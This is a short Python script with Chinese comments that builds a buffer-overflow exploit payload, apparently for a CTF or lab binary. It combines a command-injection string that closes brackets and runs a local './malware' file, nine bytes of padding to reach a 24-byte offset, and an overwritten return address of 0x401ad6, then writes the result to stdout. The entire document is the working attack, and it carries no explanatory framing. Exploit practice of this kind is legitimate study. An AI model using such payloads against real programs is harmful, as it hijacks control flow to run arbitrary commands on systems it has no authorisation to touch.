import sys
import struct

cmd = b"1));./malware;#"# 提前闭合括号，并执行 malware

padding = b"A" * 9   # 总偏移量24字节，命令长度是 15 字节，再补 9 A
ret_addr = struct.pack("<Q", 0x401ad6)   

payload = cmd + padding + ret_addr
sys.stdout.buffer.write(payload)